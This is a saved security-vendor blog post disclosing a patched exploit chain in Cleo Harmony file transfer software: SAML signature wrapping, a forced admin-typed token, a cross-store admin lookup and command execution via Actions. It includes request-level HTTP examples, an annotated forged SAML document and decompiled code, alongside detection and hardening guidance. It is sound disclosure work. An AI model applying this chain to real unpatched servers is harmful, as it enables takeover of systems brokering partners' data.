fetched 2026-12-07 by the stack library lane, public source, no request to a target host (recorded in `_knowledge/sources/SOURCES.md`, X12)

committed 2026-12-07 (fetch time not recorded; the date is the file's first commit)

[1] Compromising Cleo Harmony: A SAML Bypass Chain to Arbitrary Code Execution — armadin.com
https://www.armadin.com/blog-posts/compromising-cleo-harmony-a-saml-bypass-chain-to-arbitrary-code-execution

BREAKING

Armadin safely executes the largest recorded autonomous AI attack

SEE THE HYPERATTACK![](https://cdn.prod.website-files.com/69831a4454f985916d15832e/69832d0141102148e84f0c66_icon-interface-arrow-right.svg)

Platform Company ![Armadin logo text white.](https://cdn.prod.website-files.com/69831a4454f985916d15832e/6983272b75269c2c9f74dec6_Logo%20(45).svg) Resources Contact

Platform Company Resources Contact Request a Demo

Resources

/

Blog

# Compromising Cleo Harmony: A SAML Bypass Chain to Arbitrary Code Execution

02 Sep 2026

WRITTEN BY

Ilyass El Hadi

![Compromising Cleo Harmony: A SAML Bypass Chain to Arbitrary Code Execution](https://cdn.prod.website-files.com/6990bdba95b666f2f0a5106a/6aa2f8cedc5f1f6cba57097d_alex-shuper-nkbRuH3nGbs-unsplash-1920_sm.webp)

Contents

![](https://cdn.prod.website-files.com/69831a4454f985916d15832e/699300ebefc436bbf3609f13_icon-interface-arrow-right%20(1).svg) Back to Top

## Key Takeaways

- Armadin identified multiple vulnerabilities and went from a self-registered low-privileged account to full administrative control of Cleo Harmony (MFT). From there, a built-in product feature gave command execution as the operating system account running the Cleo service.
- The chain combined four separate flaws: a SAML XML Signature Wrapping vulnerability, a forced over-privileged token issuance, a cross-store identity confusion vulnerability (a token from one user database consumed against a different, higher-privileged one), and the Cleo “Actions” automation engine.
- The vulnerabilities now have assigned CVEs: CVE-2026-84114 covers the SAML Signature Wrapping bypass, and CVE-2026-84115 covers the forced token issuance chained with the cross-store admin lookup. Both are fixed in Harmony 5.8.1.11.
- Armadin tested all customer environments running Cleo Harmony against this chain and notified any that were affected, ahead of this public disclosure.

## Overview

Armadin obtained remote code execution (RCE) on Cleo Harmony, a popular managed file transfer (MFT) platform, through a chain of vulnerabilities requiring only a low-privileged account. MFT systems are attractive targets: they sit at the network edge and broker sensitive data between organizations, and the 2024 wave of MFT compromises showed that a single flaw can expose hundreds of downstream companies.

The work started with a decompilation-driven source review of the Harmony 5.8.x build. That turned up four independent weaknesses, each minor or unreachable on its own, which chained together as follows:

1. A SAML XML Signature Wrapping (XSW) flaw that let us assert an arbitrary identity, through the Service Provider’s (SP) `email`-attribute lookup preference. (CVE-2026-84114)
2. A token-issuance quirk that minted an over-privileged token type for every ordinary user.
3. A cross-store identity confusion vulnerability, where that token was consumed as if it belonged to a different, higher-privileged database. (CVE-2026-84115, covering items 2 and 3 together)
4. A code-execution feature built into the Cleo “Actions” automation engine.

## Background: The attack surface

Cleo Harmony exposes a Portal at `/portal` behind SAML single sign-on, a REST API under` /api/*`, a WebAdmin API under `/hapi/v1/*`, and the classic MFT protocol listeners (AS2, SFTP, and FTP). The chain below runs entirely through the SAML assertion consumer at `POST /portal` and the authentication API, and both are key to how the application works.

## CVE-2026-84114: SAML XML Signature Wrapping (XSW)

Cleo’s SAML SP verified the signature over one part of the document but read the attributes it cared about from a different unverified part, which is the textbook precondition for Signature Wrapping. Three defects made wrapping possible:

- `SamlReqResProcessor` marked every element with an `ID` attribute as a signature-reference target ( `//*[@ID] + setIdAttributeNode(true)`), letting an attacker-supplied element pose as a validly referenced node.
- `SamlSecurity` silently swallowed `SAMLSignatureProfileValidator.ValidationException`, so structural violations that should reject the document did not.
- The SP consumed `response.getAssertions().get(0)` regardless of which assertion the verified signature actually covered, so an attacker could make that first assertion the injected one.

We took a legitimately signed assertion from a low-privileged valid login and wrapped it inside a document with an outer, unsigned assertion carrying our chosen attributes. The SP validated the inner signature but consumed the outer, attacker-controlled values. The SP also performed no `InResponseTo`, `Audience`, `Recipient`, or `SubjectConfirmation` checks, so any assertion the IdP had ever signed was replayable and mutable. The value we cared about was email.

The wrapped `SAMLResponse` on the wire:

```javascript
POST /portal HTTP/1.1
Host: REDACTED
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36
Accept: */*
Content-Type: application/x-www-form-urlencoded
Content-Length: 10387
Cookie: REDACTED
Connection: close

SAMLResponse=PD94bWwgdmVyc2lvbj0iMS4wIiBlbmNvZGluZz0iVVRGLTgiPz48c2FtbDJwOlJlc3BvbnNl...(truncated)...REDACTED&RelayState=

```

POST /portal with the wrapped SAMLResponse.

Decoded and annotated, the structure looks like this:

```xml
<samlp:Response>
  <ds:Signature>
    <ds:Reference URI="#assertion-2">  <!-- signature covers assertion-2 only -->
      <ds:DigestValue>Xy3f...REDACTED</ds:DigestValue>
    </ds:Reference>
    <ds:SignatureValue>MIIC...REDACTED</ds:SignatureValue>
    <ds:X509Certificate>MIIF...REDACTED</ds:X509Certificate>
  </ds:Signature>
  <saml:Assertion ID="assertion-1">        <!-- UNSIGNED, attacker-controlled -->
    <saml:Subject>
      <saml:NameID>attacker@partner.tld</saml:NameID>
    </saml:Subject>
    <saml:AttributeStatement>
      <saml:Attribute Name="email">
        <saml:AttributeValue>Administrator</saml:AttributeValue>  <!-- the value Cleo actually reads -->
      </saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>

  <saml:Extensions>
    <saml:Assertion ID="assertion-2"> <!-- SIGNED, from an ordinary low-privileged login -->
      <saml:Subject>
        <saml:NameID>any.user@tenant.tld</saml:NameID>
      </saml:Subject>
      <!-- ...original, legitimately-signed assertion, untouched... -->
    </saml:Assertion>
  </saml:Extensions>
</samlp:Response>

```

The signature's Reference points at assertion-2. getAssertions().get(0) returns assertion-1 instead.

The ` ` inside the signature points at `assertion-2` by its `ID`, so that's the only part cryptographically verified. But `SamlReqResProcessor` marks every` ID`-bearing element as a valid reference target, and the consumer takes` response.getAssertions().get(0)`: the first ` ` in document order. That's `assertion-1`, unsigned, and ours.

The SP accepts it and returns a session for the spoofed identity:

```javascript
HTTP/1.1 302 Found
Location: https://REDACTED/portal
Content-Type: text/html
Set-Cookie: cleo.portal.sso_authentication=<redacted>; path=/; HttpOnly; Secure
Date: Mon, 04 May 2026 18:19:34 GMT
Content-Language: en
x-envoy-upstream-service-time: 12220
Server: REDACTED
Connection: close
Content-Length: 0

```

302 redirect with a session cookie for the spoofed identity.

## CVE-2026-84115: Email as a Lookup Key, and a Forced Over-Privileged Token

Cleo’s SAML SP keyed the session off the assertion’s `email` attribute rather than the signed `NameID`, pulling it from the attribute statements and using it as the lookup key. Parsing was last-write-wins, so appending a second `email` attribute after the legitimate one let us select the value that stuck. We authenticated as whichever local user held that email. Identity and `NameID` never entered into the equation.

On login, Cleo issues a refresh token. The issuer hard-codes a privileged type on every one:

```java
// LocalUser.newRefreshToken()  (decompiled, LocalUser.java:605)
public AccessToken newRefreshToken() {
    return AccessTokenFactory.getInstance().builder()
        .accessType(AccessType.UNI_ADMIN)      // hard-coded for every user
        .base64Secret(this.getOAuthSecret())
        .username(this.getNonAggregateId())    // sub = this user's own id
        .validFor(28800L).validForUnit(TimeUnit.SECONDS)
        .omniId(this.getUserId())
        .create();
}

```

LocalUser.newRefreshToken() hard-codes AccessType.UNI_ADMIN for every user.

Every LocalUser refresh token is typed `UNI_ADMIN`, genuinely signed with the listener’s OAuth secret. The danger is entirely in how it’s later consumed. Reaching issuance took one more step: `POST /api/authentication` short-circuits and just echoes the existing SSO token when a session cookie is present.

We instead hit the sibling `POST /api/authentication/refresh` endpoint with our SAML token as `Authorization: Bearer …` and the SSO cookie omitted. That skips the short-circuit and mints a fresh `UNI_ADMIN` token, with `sub` set to whatever our wrapped assertion asserted.

## Cross-Store Identity Confusion

This is the second half of CVE-2026-84115. The refresh token is issued against the SecureShare LocalUser store. However, it’s consumed by dispatching on its `UNI_ADMIN` type, which looks `sub` up in a different database, the VLNavigator administrator store (`Users.xml`), with password verification disabled:

```java
// UserUtil.getUserFromAccessToken()  (decompiled, UserUtil.java:74)
if (inspector.getType() == AccessType.UNI_ADMIN) {
    return Optional.ofNullable(
        SecureShareAuthenticator.authenticateVLNavUsers(
            inspector.getUsername(),  // sub, from the token
            null, true));             // no password, preAuthenticated
}

```

UserUtil.getUserFromAccessToken() dispatches a UNI_ADMIN token to the admin store, no password required.

`authenticateVLNavUsers(sub, null, true)` matches `sub` case-insensitively against every admin alias in `Users.xml` and, with `preAuthenticated=true`, ignores the password. The two stores share an identifier namespace only by accident. For most values the lookup just misses (`401`), which is why the vulnerability stays quiet in normal operation. It fires when `sub` collides with a real administrator name, and we controlled `sub` end to end: the SAML wrapping set the asserted identity, and the forced token issuance carried it into the token. Asserting `Administrator`, Cleo’s default admin user, returned the built-in administrator account pre-authenticated with full `VERSALEX_ADMIN`.

`sub` was treated as a lookup key in a different, more privileged store than the one that issued it, with authentication disabled.

## Putting It Together: Low-Privileged to Administrator in 4 Requests

![](https://cdn.prod.website-files.com/6990bdba95b666f2f0a5106a/6a985e959243792c827b66fa_9752dbb4.png)

The full chain: low-privileged account to administrator, in four requests.

The trickiest step is 3, since it depends entirely on one header. Here’s that request on the wire, with and without the cookie:

With the cookie present, the endpoint short-circuits and just echoes the existing access token, with no `refresh_token` in the response:

```javascript
POST /api/authentication/refresh HTTP/2
Host: REDACTED
Cookie: cleo.portal.sso_authentication=<redacted>
Authorization: Bearer <jwt, redacted>
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Length: 0

```

POST /api/authentication/refresh with both the SSO cookie and the Authorization header.

```javascript
HTTP/2 200 OK
Content-Language: en
Date: Thu, 07 May 2026 20:17:27 GMT
Content-Length: 368
Cache-Control: no-cache, no-store
Access-Control-Allow-Origin: *
Content-Type: application/json
X-Envoy-Upstream-Service-Time: 236
Server: REDACTED

{
  "token_type" : "bearer",
  "access_token" : "<jwt, redacted>",
  "user_id" : "7hiGFCr...REDACTED"
}

```

No refresh_token in the response, just the existing access token.

Drop the cookie and send only the bearer token, and the issuer falls through to `requestAccessToken(...)`, minting a fresh `UNI_ADMIN` refresh token:

```javascript
POST /api/authentication/refresh HTTP/2
Host: REDACTED
Sec-Ch-Ua-Platform: "macOS"
Authorization: Bearer <jwt, redacted>
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Length: 0

```

Same request, only the Authorization header this time, with the SSO cookie omitted.

```javascript
HTTP/2 200 OK
Content-Language: en
Date: Thu, 07 May 2026 20:17:44 GMT
Content-Length: 630
Cache-Control: no-cache, no-store
Access-Control-Allow-Origin: *
Content-Type: application/json
X-Envoy-Upstream-Service-Time: 83
Server: REDACTED

{
  "token_type" : "bearer",
  "access_token" : "<jwt, redacted>",
  "refresh_token" : "<jwt, redacted>",
  "user_id" : "7hiGFCr..REDACTED"
}

```

A fresh refresh_token, typed UNI_ADMIN, comes back.

## From Administrator to Host Command Execution

Cleo’s automation engine (“Actions”) supports a “Commands” type whose `SYSTEM` verb executes an OS command. It’s documented and on by default:

![](https://cdn.prod.website-files.com/6990bdba95b666f2f0a5106a/6a985e959243792c827b6700_d57825ac.png)

Cleo's own documentation for the SYSTEM command in Actions.

The `SYSTEM` verb runs a command through the host OS shell, using whatever identity the Cleo service runs as. On the Windows host we tested, `LexProcess.parse()` is quote-aware, so `SYSTEM "cmd /c "` forwards faithfully to `cmd.exe` with full shell semantics, and the resulting process ran as the Windows service account. From an admin session, it’s three calls: create a connection, create a Commands action, and run it.

![](https://cdn.prod.website-files.com/6990bdba95b666f2f0a5106a/6a985e959243792c827b66fd_ad430c06.png)

A Commands action running SYSTEM against the target from the WebAdmin console.

On that host, the Cleo service account was granted network access into the internal Active Directory environment, which turned our foothold on the Harmony server into a foothold inside the corporate network, reachable starting from nothing more than a low-privileged account.

## Impact

- Complete administrative compromise of an internet-facing MFT server, achievable by any low-privileged, authenticated user.
- Command execution on the underlying host OS, via built-in Actions.
- On Windows deployments, the Cleo service account commonly has network access into the internal Active Directory domain, so this can extend from the public internet into an internal foothold.
- Admin access also exposes stored configuration and the key material protecting partner credentials, enabling downstream compromise of trading-partner integrations.
- Because MFT platforms sit between organizations, control of one instance becomes a pivot into every partner’s data flows.

## Detection and Hunting Guidance

- `POST /api/authentication/refresh` calls that carry an `Authorization: Bearer` header but no SSO session cookie are abnormal for a browser client, and that combination is worth alerting on directly.
- A `UNI_ADMIN` token whose `sub` matches a built-in admin alias ( `Administrator`, `admin`), minted moments after a Portal SAML login, is a strong indicator. Correlate the token’s `sub` and `AccessType` against the identity that actually authenticated.
- Calls to `POST /api/connections`, `POST /api/actions`, and `POST /api/actions/{id}/run` from sessions that entered through the SSO Portal rather than WebAdmin deserve a look, especially a create immediately followed by a run.
- Treat any `Commands` action containing a `SYSTEM` verb as potential code execution and check it against change-management records.
- On the host, watch the Cleo service process for child processes like `cmd.exe` or `powershell.exe`. How often this fires legitimately depends on whether `Commands`/ `SYSTEM` sees routine, scripted use in your environment, so baseline it first, but an ad hoc shell child process from that service is worth an alert.
- Watch for SAML assertions where the consumed `email` diverges from the signed `NameID`, documents with multiple assertions or multiple `email` attributes, or missing `InResponseTo`/ `Audience`. These are hallmarks of wrapping.

## Defensive Considerations

- Upgrade to Harmony 5.8.1.11, which fixes CVE-2026-84114 and CVE-2026-84115.
- Disable Harmony’s built-in default administrative user after verifying it is not in use and confirming at least one non-LDAP/SSO administrator account exists with a non-guessable username. This preserves Harmony’s recommended local fallback admin while removing the guessable default admin identity required for the cross-store collision path.
- Audit Harmony access and remove any account without a documented business need; for required accounts, restrict permissions to specific shares instead of broad portal access, reducing the internal identities usable in a forged assertion attack.
- Restrict who can reach the admin API and Portal, and put Actions behind strict change control.
- Review existing Actions for unexpected `Commands`/ `SYSTEM` usage.

Two principles run through the chain: a token’s `sub` is only meaningful inside the store that issued it, and a system that trusts identity from an unverified source isn’t really authenticating the caller.

## Disclosure Timeline

- April 2026: Vulnerabilities identified during source review and live testing.
- April 2026: Armadin tested all customers running Cleo Harmony against this chain and notified any that were affected, ahead of this public disclosure.
- April 2026: Vulnerabilities reported directly to Cleo as part of a coordinated disclosure covering the broader Harmony 5.8.x review.
- May 2026: Harmony 5.8.1.11 released, fixing reported vulnerabilities.
- July 2026: Vulnerabilities submitted for public tracking (VDB-397557, VDB-397558).
- September 2026: CVE-2026-84114 and CVE-2026-84115 published.

## Acknowledgements

Thank you to Elmer Guevara for his work on the “Defensive Considerations” section.

## Stay Ahead of Whatever Threats May Come

AI-driven threats require a new approach and the right platform to keep your environment secure. Discover the value of a controlled offensive security assessment with Armadin. Request a demo.

Discover more about safe AI Hyperattacks from Armadin here.

Continue reading

![Let’s Connect at Black Hat Europe 2026](https://cdn.prod.website-files.com/6990bdba95b666f2f0a5106a/6b0f87fa5cd854914a2c40ec_BH%20Europe%20Social.png)

Event

12.2.26

Let’s Connect at Black Hat Europe 2026

![](https://cdn.prod.website-files.com/69831a4454f985916d15832e/699300ebefc436bbf3609f13_icon-interface-arrow-right%20(1).svg)

Let’s Connect at Black Hat Europe 2026

![Test Yourself Before ARTEX Does: Safely and Completely](https://cdn.prod.website-files.com/6990bdba95b666f2f0a5106a/6b0f00d93523da99d0f52126_jack-lucas-smith-oU1LQUQ8LFk-unsplash.jpg)

Blog

12.1.26

Test Yourself Before ARTEX Does: Safely and Completely

![](https://cdn.prod.website-files.com/69831a4454f985916d15832e/699300ebefc436bbf3609f13_icon-interface-arrow-right%20(1).svg)

Test Yourself Before ARTEX Does: Safely and Completely

![From Low-Severity Finding to Owning a Fortune 500 AWS Account: Kill Chains and Coffee](https://cdn.prod.website-files.com/6990bdba95b666f2f0a5106a/6b07185f6203565b2894bc13_KCC-Ryan-Lindner-Cover.png)

Blog

Podcast

Video

11.25.26

From Low-Severity Finding to Owning a Fortune 500 AWS Account: Kill Chains and Coffee

![](https://cdn.prod.website-files.com/69831a4454f985916d15832e/699300ebefc436bbf3609f13_icon-interface-arrow-right%20(1).svg)

From Low-Severity Finding to Owning a Fortune 500 AWS Account: Kill Chains and Coffee

![](https://cdn.prod.website-files.com/69831a4454f985916d15832e/6a904c91e36c919ed61a1a21_footer_logo.svg)

EXPLORE

Platform Company Resources Armadin Demo Trust Center

Contact

Contact

Careers

FOLLOW US

LinkedIn YouTube X

![](https://cdn.prod.website-files.com/69831a4454f985916d15832e/6a904c91e36c919ed61a1a21_footer_logo.svg)

© Copyright 2026  -  Armadin

![](https://cdn.prod.website-files.com/69831a4454f985916d15832e/698dcb66d4923c02f2907b64_Group%20(78).svg)![](https://cdn.prod.website-files.com/69831a4454f985916d15832e/698dcb660cb9dd7866b436de_Group%20(79).svg)

Privacy Policy Terms and Conditions

```json
{
  "@context": "https://schema.org",
  "@type": "BlogPosting",
  "headline": "Compromising Cleo Harmony: A SAML Bypass Chain to Arbitrary Code Execution",
  "description": "",
  "url": "/blog-posts/compromising-cleo-harmony-a-saml-bypass-chain-to-arbitrary-code-execution",
  "datePublished": "2026-09-02T14:00:00.000Z",
  "dateModified": "2026-09-30T18:36:18.862Z",
  "image": "https://cdn.prod.website-files.com/6990bdba95b666f2f0a5106a/6aa2f8cedc5f1f6cba57097d_alex-shuper-nkbRuH3nGbs-unsplash-1920_sm.webp",
  "author": {
    "@type": "Organization",
    "name": "Armadin"
  },
  "publisher": {
    "@type": "Organization",
    "name": "Armadin",
    "logo": {
      "@type": "ImageObject",
      "url": "https://cdn.prod.website-files.com/69831a4454f985916d15832e/6983272b75269c2c9f74dec6_Logo%20(45).svg"
    }
  },
  "inLanguage": "en"
}

```
